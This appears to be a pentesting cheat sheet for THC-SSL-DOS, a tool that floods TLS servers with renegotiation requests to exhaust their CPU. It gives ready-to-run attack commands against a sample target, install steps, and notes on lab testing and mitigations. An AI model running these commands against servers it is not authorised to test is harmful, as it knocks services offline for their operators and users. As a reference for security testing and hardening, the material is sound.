# Introduction

+ THC-SSL-DOS is a proof-of-concept tool that exploits weaknesses in the TLS/SSL handshake renegotiation.
+ Opens hundreds of TLS handshakes and forces renegotiation to exhaust server CPU — asymmetric cost attack.
+ One attacking machine can take down a much stronger host if the server supports renegotiation.
+ Mostly relevant to legacy TLS servers; TLS 1.3 + modern stacks are largely immune.

# Commands

1. **Attack a target with 500 connections:**
```bash
$ thc-ssl-dos -l 500 192.168.1.10 443
```

2. **Single connection, no acceptance delay:**
```bash
$ thc-ssl-dos 192.168.1.10 443
```

3. **Wait for accept loop, conservative rate:**
```bash
$ thc-ssl-dos -w 100 -l 100 192.168.1.10 443
```

## Options

+ `-l N` — number of accepted connections.
+ `-w N` — wait/delay factor between attempts.
+ `target port` — positional args, host and port.

## Notes

+ Test on a lab or your own server — modern OpenSSL disables renegotiation by default, so it often fizzes.
+ Mitigation: disable renegotiation, use tengine-rated limits, or a load balancer (Cloudflare/ELB).
+ Verify by watching server CPU while the tool runs (`top`, `dstat`).
+ On Kali: `apt install thc-ssl-dos`.
+ On Arch: `yay -S thc-ssl-dos` (AUR).
+ Written by van Hauser / THC — pair with `openssl s_client -reconnect` to inspect renegotiation behavior first.
